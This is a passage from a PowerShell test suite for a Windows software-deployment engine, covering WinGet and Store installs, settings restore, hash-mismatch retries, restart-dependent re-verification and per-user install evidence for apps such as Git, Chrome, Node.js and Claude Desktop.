    [IO.File]::WriteAllText((Join-Path $b.Path 'data\vscode\settings.json'), '{ "injected": true }')
    $c = New-AppTestConfig -Packages $script:Sim.Packages -Overrides (Get-Phase6Overrides $b)
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'follow-up'
    Assert-Equal (Get-Result $c).settingsBackup.status 'Invalid' 'rejected as invalid'
    Assert-True (-not (Test-Path (Join-Path $script:Wdb.Env.APPDATA 'Code'))) 'nothing written'
    Assert-True (-not (Test-Path (Join-Path $c.dataRoot "Backup\$($b.Manifest.backupId)"))) 'not staged'
}

$tests['Phase 6: an interrupted restore is completed without rewriting what was restored'] = {
    Reset-Sim @((New-SimPackage 'Microsoft.VisualStudioCode'))
    $b = New-Phase6Backup
    $c = New-AppTestConfig -Packages $script:Sim.Packages -Overrides (Get-Phase6Overrides $b)
    [void] (Invoke-Logons $c)
    $settings = Join-Path $script:Wdb.Env.APPDATA 'Code\User\settings.json'
    $stamp = (Get-Item $settings).LastWriteTimeUtc
    # Simulate a power loss in the middle of the vscode restore: state says Installing, no result yet.
    $paths = Get-WdaPaths $c
    $st = Read-WdaState $paths
    $st.settings['vscode'].status = 'Installing'; $st.final = $null
    Save-WdaState $st $paths
    Remove-Item -LiteralPath $paths.Result, $paths.Marker -Force
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'finished'
    $s = Get-Settings (Get-Result $c) 'vscode'
    Assert-Equal $s.restoreOutcome 'ConfigurationRestored' 'restored'
    Assert-True (@($s.history | Where-Object { $_.result -eq 'Interrupted' }).Count -eq 1) 'interruption recorded'
    Assert-Equal (Get-Item $settings).LastWriteTimeUtc $stamp 'the restored file was verified, not written again'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'no reinstall'
}

$tests['Phase 6: settings wait for an application that needs a restart, and for a running application within bounds'] = {
    Reset-Sim @((New-SimPackage 'Microsoft.VisualStudioCode' 'reboot-finish'), (New-SimPackage 'Notepad++.Notepad++'))
    $b = New-Phase6Backup
    $script:Wdb.Running = @('notepad++')
    $c = New-AppTestConfig -Packages $script:Sim.Packages -Overrides (Get-Phase6Overrides $b @('vscode', 'notepadpp'))
    $o = Invoke-Logons $c
    Assert-True ('Rebooting' -in $o) 'restarted for VS Code'
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'follow-up'
    $r = Get-Result $c
    Assert-Equal (Get-Settings $r 'vscode').restoreOutcome 'ConfigurationRestored' 'restored after the restart'
    $n = Get-Settings $r 'notepadpp'
    Assert-Equal "$($n.status)/$($n.restoreOutcome)" 'RequiresInteraction/WaitingForUser' 'a running Notepad++ is not overwritten'
    Assert-Equal $n.totalAttempts 3 'bounded by the attempt limit'
    Assert-True ($n.message -match 'Close Notepad\+\+') 'tells the user what to do'
    $script:Wdb.Running = @()
    Assert-Equal (Invoke-WdaRetry $c -AllFailed).Outcome 'Accepted' 'retry after closing it'
    Assert-Equal (Invoke-Logons $c)[-1] 'Finished:Succeeded' 'restored'
}

$tests['Phase 6: a configuration without a restore plan behaves exactly as before'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig -Packages $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $r = Get-Result $c
    Assert-True (-not ($r.PSObject.Properties.Name -contains 'settings')) 'no settings in the result'
    Assert-True (-not (Test-Path (Join-Path $c.dataRoot 'Applications\restoration.json'))) 'no restoration file'
}

# ------------------------------------------------------------------------------------------------
# Engine 1.6.0: package-aware verification, outcomes, re-verification, hash mismatch, VC++ runtimes
# ------------------------------------------------------------------------------------------------

<# A simulated package with a catalog verify block and the evidence its installation leaves. #>
function New-VPkg {
    param([string] $Id, [string] $Behavior = 'ok-unlisted', [hashtable] $Verify = @{}, [object[]] $Leaves = @(), [string] $Source = 'winget')
    $s = New-SimPackage $Id $Behavior -Source $Source
    $s.Verify = $Verify
    $s.Leaves = @($Leaves)
    $s
}
function Get-Evidence { param($Pkg, [string] $Kind) @($Pkg.verificationEvidence | Where-Object { $_.kind -eq $Kind }) }

$tests['engine 1.6.0: exact selection: explicit id, --exact and --source for WinGet and the Store; verification never uses PATH'] = {
    Reset-Sim @((New-VPkg 'Git.Git' 'ok' @{ uninstall = @('Git') } @(@{ Kind = 'uninstall'; Hive = 'Machine64'; Name = 'Git'; Version = '2.51.0' })),
                (New-VPkg '9PLM9XGG6VKS' 'ok-unlisted' @{ appx = @('OpenAI.ChatGPT-Desktop') } @(@{ Kind = 'appx'; Name = 'OpenAI.ChatGPT-Desktop'; Version = '1.2025.1.0' }) -Source msstore))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    Assert-Equal ($script:Sim.Packages[0].Args -join ' ') 'install --id Git.Git --exact --source winget --silent --no-upgrade --accept-package-agreements --accept-source-agreements --disable-interactivity' 'winget command'
    Assert-Equal ($script:Sim.Packages[1].Args -join ' ') 'install --id 9PLM9XGG6VKS --exact --source msstore --silent --no-upgrade --accept-package-agreements --accept-source-agreements --disable-interactivity' 'store command'
    Assert-True (-not (@($script:Sim.Probes) -match '(?i)path|where\.exe|node -v')) 'no PATH lookups'
    Assert-True (-not (@($script:Sim.Packages | ForEach-Object { @($_.Args) }) -match 'ignore-security-hash')) 'the hash check is never skipped'
}

$tests['engine 1.6.0: hash mismatch: source refreshed, only that package''s stale download removed, one retry, installed and verified'] = {
    Reset-Sim @((New-VPkg 'Google.Chrome' 'hash-once' @{ uninstall = @('Google Chrome') } @()), (New-SimPackage 'Git.Git'))
    $script:Sim.Packages[0].Leaves = @()
    $tmp = $script:Sim.WinGetTemp
    foreach ($d in 'Google.Chrome.1.2.3', 'Google.Chrome', 'Google.Chrome.Beta.1.2.3', 'Google.ChromeX', 'Other.App.1.2.3') { New-Item -ItemType Directory -Path (Join-Path $tmp $d) -Force | Out-Null; [IO.File]::WriteAllText((Join-Path (Join-Path $tmp $d) 'setup.exe'), 'MZ') }
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'installed after the refresh'
    $p = Get-Pkg (Get-Result $c) 'Google.Chrome'
    Assert-Equal "$($p.status) $($p.outcome) $($p.verification)" 'Succeeded InstalledVerified Verified' 'verified by winget list after the retry'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 2 'exactly one retry'
    Assert-Equal ($script:Sim.SourceUpdates -join ',') 'winget' 'source update for that source, once'
    Assert-Equal "$($p.hashMismatch.packageIdentifier) $($p.hashMismatch.source) $($p.hashMismatch.version) $($p.hashMismatch.occurrences)" 'Google.Chrome winget 1.2.3 1' 'hash mismatch evidence'
    Assert-True ($p.hashMismatch.message -match 'Installer hash does not match') "WinGet's exact message kept ($($p.hashMismatch.message))"
    Assert-True ($p.hashMismatch.sourceUpdated -and $p.hashMismatch.retried) 'refreshed and retried'
    Assert-Equal (@($p.hashMismatch.staleDownloadsRemoved | ForEach-Object { Split-Path -Leaf $_ }) -join ',') 'Google.Chrome,Google.Chrome.1.2.3' 'exactly the package folders'
    foreach ($kept in 'Google.Chrome.Beta.1.2.3', 'Google.ChromeX', 'Other.App.1.2.3') { Assert-True (Test-Path -LiteralPath (Join-Path $tmp $kept)) "$kept is left alone" }
    Assert-True (-not (Test-Path -LiteralPath (Join-Path $tmp 'Google.Chrome.1.2.3'))) 'stale download removed'
    Remove-Item -LiteralPath $tmp -Recurse -Force
}

$tests['engine 1.6.0: persistent hash mismatch: HashMismatch with evidence, never skipped, the other applications continue'] = {
    Reset-Sim @((New-SimPackage 'Google.Chrome' 'hash'), (New-VPkg 'Git.Git' 'ok-unlisted' @{ uninstall = @('Git') } @(@{ Kind = 'uninstall'; Hive = 'Machine64'; Name = 'Git'; Version = '2.51.0' })))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    $r = Get-Result $c
    $p = Get-Pkg $r 'Google.Chrome'
    Assert-Equal "$($p.status) $($p.failureClass) $($p.outcome) $($p.verification) $($p.retryable)" 'Failed HashMismatch InstallationFailed NotApplicable False' 'recorded as HashMismatch'
    Assert-Equal "$($p.hashMismatch.occurrences) $($p.hashMismatch.version) $($p.hashMismatch.retried)" '2 1.2.3 True' 'two mismatches, one retry'
    Assert-True ($p.message -match 'WinGet: Installer hash does not match') 'the message carries WinGet''s words'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 2 'never more than one retry'
    foreach ($a in @($script:Sim.Packages[0].AllArgs)) { Assert-True (-not (@($a) -match 'ignore-security-hash|override')) 'the hash check is never weakened' }
    $g = Get-Pkg $r 'Git.Git'
    Assert-Equal "$($g.status) $($g.outcome)" 'Succeeded InstalledVerified' 'Git continues and is verified'
    Assert-Equal (@(Get-Evidence $g 'uninstall')[0].where) 'machine' 'uninstall evidence on the machine'
}

$tests['engine 1.6.0: installer error classes are distinguished (Network, Download, Source, Installer, Blocked, Unavailable) and the queue continues'] = {
    $codes = [ordered]@{ 'Vendor.Net' = 0x8A150107; 'Vendor.Dl' = 0x8A150008; 'Vendor.Src' = 0x8A150045; 'Vendor.Inst' = 0x8A150006; 'Vendor.Policy' = 0x8A15003A; 'Vendor.Arch' = 0x8A150113 }
    $pk = @(foreach ($k in $codes.Keys) { $s = New-SimPackage $k 'code'; $s.Code = $codes[$k]; $s }) + @(New-SimPackage 'Git.Git')
    Reset-Sim $pk
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 1 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    $r = Get-Result $c
    $got = (@($codes.Keys) | ForEach-Object { $x = Get-Pkg $r $_; "$($x.failureClass)/$($x.outcome)" }) -join ' '
    Assert-Equal $got 'Network/InstallationFailed Download/InstallationFailed Source/InstallationFailed Installer/InstallationFailed Blocked/InstallationFailed Unavailable/PackageUnavailable' 'classes and outcomes'
    Assert-Equal (Get-Pkg $r 'Vendor.Policy').lifecycle 'FailedPermanent' 'blocked by policy is permanent'
    Assert-Equal (Get-Pkg $r 'Git.Git').outcome 'InstalledVerified' 'an isolated failure does not stop the others'
    Assert-Equal $r.counts.succeeded 1 'one verified success'
}

$tests['engine 1.6.0: evidence only after a restart (after: restart): restart, verify, never reinstalled'] = {
    Reset-Sim @((New-VPkg 'Vendor.Driverish' 'ok-after-boot' @{ uninstall = @('Vendorish Tool'); after = 'restart' } @(@{ Kind = 'uninstall'; Hive = 'Machine64'; Name = 'Vendorish Tool'; Version = '5.0' })))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-True ('Rebooting' -in $o) 'restarted for its evidence'
    Assert-Equal $o[-1] 'Finished:Succeeded' 'verified after the restart'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Driverish'
    Assert-Equal "$($p.status) $($p.outcome) $($p.verification)" 'Succeeded InstalledVerified Verified' 'verified'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'installed once'
}

$tests['engine 1.6.0: restart required while restarts are not allowed: RestartOrSignInRequired, re-verified at the next start after the restart'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Reboot' 'reboot-finish'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ restartPolicy = 'never' }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'follow-up'
    $r = Get-Result $c
    $p = Get-Pkg $r 'Vendor.Reboot'
    Assert-Equal "$($p.status) $($p.outcome) $($p.verification) $($p.failureClass)" 'RequiresRestart RestartOrSignInRequired Pending RebootRequired' 'waits for a restart'
    Assert-True (-not $script:Sim.TaskRemoved) 'the task stays for the re-verification'
    Assert-True (Test-Marker $c) 'marker written (the stage is final)'
    # The person restarts the computer; the engine starts at sign-in.
    $script:Sim.Boots++; $script:Sim.Packages[0].Installed = $true; $script:Sim.Now = $script:Sim.Now.AddHours(2)
    Assert-Equal (Invoke-WdaMain $c) 'Reverified:Succeeded' 're-verification start'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Reboot'
    Assert-Equal "$($p.status) $($p.outcome)" 'Succeeded InstalledVerified' 'verified after the restart'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'nothing installed again'
    Assert-True $script:Sim.TaskRemoved 'task removed once nothing is pending'
    Assert-Equal (Invoke-WdaMain $c) 'AlreadyFinished' 'later starts do nothing'
}

$tests['engine 1.6.0: evidence written before the restart never clears it: same boot and -Mode Verify keep RequiresRestart; only a real restart does'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Reboot' 'reboot-finish'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ restartPolicy = 'never' }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'follow-up'
    # The installer already wrote its uninstall entry, but the computer has not restarted (same boot).
    $script:Sim.Packages[0].Installed = $true; $script:Sim.Now = $script:Sim.Now.AddHours(1)
    Assert-Equal (Invoke-WdaMain $c) 'Reverified:CompletedWithFollowUp' 'hourly start in the same boot'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Reboot'
    Assert-Equal "$($p.status) $($p.outcome) $($p.verification)" 'RequiresRestart RestartOrSignInRequired Pending' 'evidence alone does not clear the restart'
    $v = Invoke-WdaVerify $c
    Assert-Equal $v.ExitCode 10 '-Mode Verify: still pending'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Reboot'
    Assert-Equal "$($p.status) $($p.verification)" 'RequiresRestart Pending' '-Mode Verify never clears a restart'
    Assert-True (-not $script:Sim.TaskRemoved) 'the task stays for the re-verification after the restart'
    # The person restarts the computer.
    $script:Sim.Boots++; $script:Sim.Now = $script:Sim.Now.AddHours(1)
    Assert-Equal (Invoke-WdaMain $c) 'Reverified:Succeeded' 'after the restart'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.Reboot').status 'Succeeded' 'verified after the real restart'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'nothing installed again'
}

$tests['engine 1.6.0: per-user evidence is checked for the account that installed, even when another administrator (or SYSTEM) runs -Mode Verify'] = {
    $alex = 'S-1-5-21-1111111111-2222222222-3333333333-1001'
    $admin = 'S-1-5-21-1111111111-2222222222-3333333333-1002'
    $a = Select-WdaVerifyAccount 'PC\Alex' $alex $null
    Assert-Equal "$($a.Name) $($a.IsEngineAccount) $($a.Console)" 'PC\Alex True False' 'no record: the current account'
    $a = Select-WdaVerifyAccount 'PC\Admin' $admin @{ name = 'PC\Alex'; sid = $alex }
    Assert-Equal "$($a.Name) $($a.Sid) $($a.IsEngineAccount)" "PC\Alex $alex False" 'another administrator: the recorded deployment user'
    $a = Select-WdaVerifyAccount 'NT AUTHORITY\SYSTEM' 'S-1-5-18' @{ name = 'PC\Alex'; sid = $alex }
    Assert-Equal "$($a.Name) $($a.Console)" 'PC\Alex False' 'SYSTEM: the recorded deployment user, not the console user'
    Assert-True (Select-WdaVerifyAccount 'NT AUTHORITY\SYSTEM' 'S-1-5-18' $null).Console 'SYSTEM without a record: the console user'
    Assert-Equal (Select-WdaVerifyAccount 'PC\Admin' $admin @{ name = 'x'; sid = 'S-1-5-18' }).Name 'PC\Admin' 'a recorded value that is not a user account is ignored'
    # The installing run records its own account in state.json.
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $st = Get-Content -Raw (Get-StateFile $c) | ConvertFrom-Json
    Assert-Equal "$($st.engineUser.name) $($st.engineUser.sid)" "$($script:Sim.User.Name) $($script:Sim.User.Sid)" 'recorded by the installing run'
}

$tests['engine 1.6.0: uninstall evidence in the 64-bit, WOW6432Node and per-user hives, by display-name prefix only'] = {
    Reset-Sim @((New-VPkg 'Vendor.SixtyFour' -Verify @{ uninstall = @('Sixty Four App') } -Leaves @(@{ Kind = 'uninstall'; Hive = 'Machine64'; Name = 'Sixty Four App 3.1'; Version = '3.1' })),
                (New-VPkg 'Vendor.ThirtyTwo' -Verify @{ uninstall = @('Thirty Two App') } -Leaves @(@{ Kind = 'uninstall'; Hive = 'Machine32'; Name = 'Thirty Two App'; Version = '7.0' })),
                (New-VPkg 'Vendor.PerUser' -Verify @{ uninstall = @('Per User App') } -Leaves @(@{ Kind = 'uninstall'; Hive = 'User'; Name = 'Per User App'; Version = '1.0' })),
                (New-VPkg 'Vendor.Substring' -Verify @{ uninstall = @('Hidden App') } -Leaves @(@{ Kind = 'uninstall'; Hive = 'Machine64'; Name = 'Helper for Hidden App'; Version = '1.0' })))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'the substring-only package is a follow-up'
    $r = Get-Result $c
    $w = @{}
    foreach ($id in 'Vendor.SixtyFour', 'Vendor.ThirtyTwo', 'Vendor.PerUser') { $x = Get-Pkg $r $id; Assert-Equal $x.outcome 'InstalledVerified' "$id verified"; $w[$id] = (@(Get-Evidence $x 'uninstall')[0]) }
    Assert-True ($w['Vendor.SixtyFour'].detail -match '64-bit' -and $w['Vendor.SixtyFour'].where -eq 'machine') '64-bit record'
    Assert-True ($w['Vendor.ThirtyTwo'].detail -match '32-bit' -and $w['Vendor.ThirtyTwo'].where -eq 'machine') 'WOW6432Node record'
    Assert-Equal $w['Vendor.PerUser'].where 'user:TEST\Alex' 'per-user hive of the deployment user'
    Assert-Equal (Get-Pkg $r 'Vendor.ThirtyTwo').installedVersion '7.0' 'version from the record'
    $s = Get-Pkg $r 'Vendor.Substring'
    Assert-Equal "$($s.status) $($s.outcome) $($s.verification) $($s.failureClass) $($s.detection)" 'Succeeded InstallerSucceededVerificationFailed Failed Verification Unconfirmed' 'a substring elsewhere in the name is not evidence'
}

$tests['engine 1.6.0: AppX evidence: registered for the user (ChatGPT from the Store) or provisioned (skipped, not installed)'] = {
    Reset-Sim @((New-VPkg '9PLM9XGG6VKS' 'ok-unlisted' @{ appx = @('OpenAI.ChatGPT-Desktop'); perUser = $true } @(@{ Kind = 'appx'; Name = 'OpenAI.ChatGPT-Desktop'; Version = '1.2025.1.0' }) -Source msstore),
                (New-VPkg '9WZDNCRFJ3PV' 'ok' @{ appx = @('Microsoft.WindowsCalculatorPro') } @() -Source msstore))
    $script:Sim.AppxProvisioned = @(@{ Name = 'Microsoft.WindowsCalculatorPro'; Version = '11.2.0.0' })
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $r = Get-Result $c
    $g = Get-Pkg $r '9PLM9XGG6VKS'
    $ev = @(Get-Evidence $g 'appx')[0]
    Assert-Equal "$($g.outcome) $($ev.where) $($g.installedVersion)" 'InstalledVerified user:TEST\Alex 1.2025.1.0' 'registered for the user'
    $p = Get-Pkg $r '9WZDNCRFJ3PV'
    Assert-Equal "$($p.status) $($p.outcome) $(@(Get-Evidence $p 'appx')[0].where)" 'AlreadyInstalled InstalledVerified provisioned' 'provisioned package counts'
    Assert-Equal $script:Sim.Packages[1].InstallCalls 0 'not installed again'
}

$tests['engine 1.6.0: Node.js is verified from its file and uninstall record, never from the stale PATH of the running process'] = {
    $savedPath = $env:PATH
    try {
        $env:PATH = 'C:\Windows\System32'
        Reset-Sim @((New-VPkg 'OpenJS.NodeJS.LTS' 'ok-unlisted' @{ uninstall = @('Node.js'); files = @('%ProgramFiles%\nodejs\node.exe') } @(
            @{ Kind = 'file'; Path = 'C:\Program Files\nodejs\node.exe'; Version = '22.11.0.0' }, @{ Kind = 'uninstall'; Hive = 'Machine64'; Name = 'Node.js'; Version = '22.11.0' })))
        $c = New-AppTestConfig $script:Sim.Packages
        $o = Invoke-Logons $c
        Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
        $p = Get-Pkg (Get-Result $c) 'OpenJS.NodeJS.LTS'
        Assert-Equal "$($p.outcome) $($p.installedVersion)" 'InstalledVerified 22.11.0.0' 'verified, with the file version'
        $f = @(Get-Evidence $p 'file')[0]
        Assert-Equal "$($f.detail)|$($f.where)" 'C:\Program Files\nodejs\node.exe|machine' 'file evidence under the resolved root'
        Assert-True (@($p.verificationEvidence | Where-Object { $_.kind -eq 'winget' }).Count -eq 0) 'winget list did not show it, the evidence did'
        Assert-True (-not (@($script:Sim.Probes) -match '(?i)\bpath\b|node -v')) 'no PATH lookup'
    } finally { $env:PATH = $savedPath }
}

$tests['engine 1.6.0: Visual C++ 2015+ x86 is detected independently of x64 (WOW6432Node); installed runtimes are skipped; inventory lists every runtime'] = {
    $k64 = 'HKLM\SOFTWARE\Microsoft\VisualStudio\14.0\VC\Runtimes\X64'
    $k86 = 'HKLM\SOFTWARE\Microsoft\VisualStudio\14.0\VC\Runtimes\X86'
    $x64 = New-VPkg 'Microsoft.VCRedist.2015+.x64' 'ok' @{ registry = @(@{ key = $k64; name = 'Installed'; equals = '1'; view = '64' }) } @()
    $x86 = New-VPkg 'Microsoft.VCRedist.2015+.x86' 'ok' @{ registry = @(@{ key = $k86; name = 'Installed'; equals = '1'; view = '32' }) } @(@{ Kind = 'registry'; View = '32'; Key = $k86; Name = 'Installed'; Value = 1 })
    $x86.Installed = $true   # WinGet's own record claims it; only the 32-bit runtime key decides.
    Reset-Sim @($x64, $x86)
    $script:Sim.Registry["64|$k64|Installed"] = 1
    $script:Sim.Registry["64|$k64|Version"] = 'v14.40.33810.00'
    $script:Sim.Registry["32|$k86|Installed"] = 0
    $script:Sim.Uninstall.Machine32 = @(@{ DisplayName = 'Microsoft Visual C++ 2015-2022 Redistributable (x64) - 14.40.33810'; DisplayVersion = '14.40.33810.0' },
                                        @{ DisplayName = 'Microsoft Visual C++ 2013 Redistributable (x86) - 12.0.40664'; DisplayVersion = '12.0.40664.0' },
                                        @{ DisplayName = 'Microsoft Visual C++ 2005 Redistributable'; DisplayVersion = '8.0.61001' })
    $script:Sim.Uninstall.Machine64 = @(@{ DisplayName = 'Microsoft Visual C++ 2010  x64 Redistributable - 10.0.40219'; DisplayVersion = '10.0.40219' },
                                        @{ DisplayName = 'Microsoft Visual C++ 2022 X64 Minimum Runtime - 14.40.33810'; DisplayVersion = '14.40.33810' })
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $r = Get-Result $c
    $a = Get-Pkg $r 'Microsoft.VCRedist.2015+.x64'
    Assert-Equal "$($a.status) $($a.outcome) $($script:Sim.Packages[0].InstallCalls)" 'AlreadyInstalled InstalledVerified 0' 'x64 runtime present: skipped, not reinstalled'
    $b = Get-Pkg $r 'Microsoft.VCRedist.2015+.x86'
    Assert-Equal "$($b.status) $($b.outcome) $($script:Sim.Packages[1].InstallCalls)" 'Succeeded InstalledVerified 1' 'x86 is not satisfied by x64 (nor by WinGet''s record): installed'
    Assert-True ((@(Get-Evidence $b 'registry')[0].detail) -match 'Runtimes\\X86\\Installed = 1 \(32-bit view\)') 'x86 evidence from the 32-bit view'
    Assert-True (@($script:Sim.Probes) -contains "registry:32:$k86\Installed") 'x86 checked in the WOW6432Node view'
    $inv = @(Get-WdaRuntimeInventory)
    [string[]] $names = @($inv | ForEach-Object { "$($_.family)/$($_.architecture)/$($_.source)" })
    [Array]::Sort($names, [StringComparer]::Ordinal)
    $got = $names -join ' '
    Assert-Equal $got '2005/x86/uninstall 2010/x64/uninstall 2013/x86/uninstall 2015+/x64/runtimeKey 2015+/x86/runtimeKey 2015-2022/x64/uninstall' 'inventory (Minimum Runtime components are not listed)'
    Assert-Equal (@($inv | Where-Object { $_.family -eq '2015+' -and $_.architecture -eq 'x64' })[0].version) '14.40.33810.00' 'runtime key version'
    Assert-Equal @($r.runtimes).Count 6 'result.json carries the inventory'
}

$tests['engine 1.6.0: Claude Desktop per user: evidence only in the user''s hive and LocalAppData verifies it'] = {
    Reset-Sim @((New-VPkg 'Anthropic.Claude' 'ok-unlisted' @{ uninstall = @('Claude'); files = @('%LocalAppData%\AnthropicClaude\claude.exe'); perUser = $true } @(
        @{ Kind = 'uninstall'; Hive = 'User'; Name = 'Claude'; Version = '0.9.3' }, @{ Kind = 'file'; Path = 'C:\Users\Alex\AppData\Local\AnthropicClaude\claude.exe'; Version = '0.9.3.0' })))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $p = Get-Pkg (Get-Result $c) 'Anthropic.Claude'
    Assert-Equal "$($p.outcome) $($p.installedVersion)" 'InstalledVerified 0.9.3.0' 'verified'
    Assert-Equal ((@($p.verificationEvidence) | ForEach-Object { "$($_.kind)@$($_.where)" }) -join ' ') 'uninstall@user:TEST\Alex file@user:TEST\Alex' 'evidence in the user''s hive and profile'
    Assert-True (-not (@($script:Sim.Probes) -match '(?i)systemprofile|config\\systemprofile')) 'the SYSTEM profile is never used'
}

$tests['engine 1.6.0: Claude Desktop per user, user hive not loaded: Pending (not a success), re-verified at the next sign-in'] = {
    $leaves = @(@{ Kind = 'uninstall'; Hive = 'User'; Name = 'Claude'; Version = '0.9.3' }, @{ Kind = 'file'; Path = 'C:\Users\Alex\AppData\Local\AnthropicClaude\claude.exe'; Version = '0.9.3.0' })
    Reset-Sim @((New-VPkg 'Anthropic.Claude' 'ok' @{ uninstall = @('Claude'); files = @('%LocalAppData%\AnthropicClaude\claude.exe'); perUser = $true } @()), (New-SimPackage 'Git.Git'))
    $script:Sim.User = @{ Name = 'TEST\Alex'; Sid = 'S-1-5-21-1000-2000-3000-1001'; ProfilePath = ''; HiveLoaded = $false; IsEngineAccount = $false }
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'never green while unverified'
    $r = Get-Result $c
    $p = Get-Pkg $r 'Anthropic.Claude'
    Assert-Equal "$($p.status) $($p.verification) $($p.outcome)" 'Succeeded Pending InstallerSucceededVerificationPending' 'pending'
    Assert-True ($p.verificationNote -match 'winget list was not run') 'WinGet''s record is not read from another account'
    Assert-Equal "$($r.counts.succeeded) $($r.counts.verificationPending)" '1 1' 'not counted as a success'
    Assert-True (-not $script:Sim.TaskRemoved) 'task kept for the re-verification'
    Assert-True (@($r.followUp) -match 'InstallerSucceededVerificationPending') 'follow-up lists it'
    # The user signs in: the hive and profile are there, and so is the evidence.
    $script:Sim.User = @{ Name = 'TEST\Alex'; Sid = 'S-1-5-21-1000-2000-3000-1001'; ProfilePath = 'C:\Users\Alex'; HiveLoaded = $true; IsEngineAccount = $false }
    $script:Sim.Packages[0].Leaves = $leaves; Add-SimEvidence $script:Sim.Packages[0]
    $script:Sim.Now = $script:Sim.Now.AddHours(20)
    Assert-Equal (Invoke-WdaMain $c) 'Reverified:Succeeded' 're-verified at the sign-in'
    $r = Get-Result $c
    $p = Get-Pkg $r 'Anthropic.Claude'
    Assert-Equal "$($p.status) $($p.verification) $($p.outcome)" 'Succeeded Verified InstalledVerified' 'verified'
    Assert-Equal "$($r.status) $($r.counts.succeeded) $($r.reverification.starts)" 'Succeeded 2 1' 'result rewritten'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'not installed again'
    Assert-True $script:Sim.TaskRemoved 'task removed'
    Assert-True ((Get-Content -LiteralPath (Join-Path $c.dataRoot 'state\applications.done') -Raw) -match 'Succeeded') 'marker updated'
}

$tests['engine 1.6.0: a pending verification that never resolves becomes Failed when the re-verification budget ends (bounded)'] = {
    Reset-Sim @((New-VPkg 'Vendor.SignIn' 'ok-unlisted' @{ uninstall = @('Sign In App'); after = 'signIn' } @()))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $p = Get-Pkg (Get-Result $c) 'Vendor.SignIn'
    Assert-Equal "$($p.verification) $($p.outcome)" 'Pending RestartOrSignInRequired' 'waits for a sign-in'
    $outs = @()
    for ($i = 0; $i -lt 60; $i++) { $script:Sim.Now = $script:Sim.Now.AddHours(1); $o = Invoke-WdaMain $c; $outs += $o; if ($o -eq 'AlreadyFinished') { break } }
    Assert-True ($outs.Count -le $script:ReverifyMaxStarts + 1) "bounded ($($outs.Count) starts)"
    $p = Get-Pkg (Get-Result $c) 'Vendor.SignIn'
    Assert-Equal "$($p.verification) $($p.outcome) $($p.failureClass)" 'Failed InstallerSucceededVerificationFailed Verification' 'no evidence in the end: failed verification'
    Assert-True $script:Sim.TaskRemoved 'task removed at the end of the budget'
}

$tests['engine 1.6.0: Adobe Reader: an "Apps & features" display-name prefix is evidence; already installed means skipped, no install call'] = {
    Reset-Sim @((New-VPkg 'Adobe.Acrobat.Reader.64-bit' 'ok' @{ uninstall = @('Adobe Acrobat (64-bit)') } @()))
    $script:Sim.Uninstall.Machine64 = @(@{ DisplayName = 'Adobe Acrobat (64-bit)'; DisplayVersion = '25.001.20474' })
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $p = Get-Pkg (Get-Result $c) 'Adobe.Acrobat.Reader.64-bit'
    Assert-Equal "$($p.status) $($p.outcome) $($p.installedVersion)" 'AlreadyInstalled InstalledVerified 25.001.20474' 'already installed, with evidence'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'no install call'
    Assert-True ($p.message -match 'Adobe Acrobat \(64-bit\)') 'the message names the evidence'
}

